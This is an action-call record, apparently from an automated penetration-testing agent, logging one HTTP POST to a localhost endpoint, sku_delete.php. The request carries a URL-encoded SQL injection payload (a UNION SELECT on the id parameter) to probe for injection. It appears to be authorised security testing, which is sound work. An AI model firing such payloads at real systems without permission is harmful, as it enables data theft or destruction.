# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if sku_delete.php id parameter is vulnerable to SQL injection via UNION SELECT and stacked queries","directly_call_identifier":"test_sku_delete_sqli_union","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"id=1%27+UNION+SELECT+1%2C2%2C3%2C4%2C5--","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_delete.php"}}
```

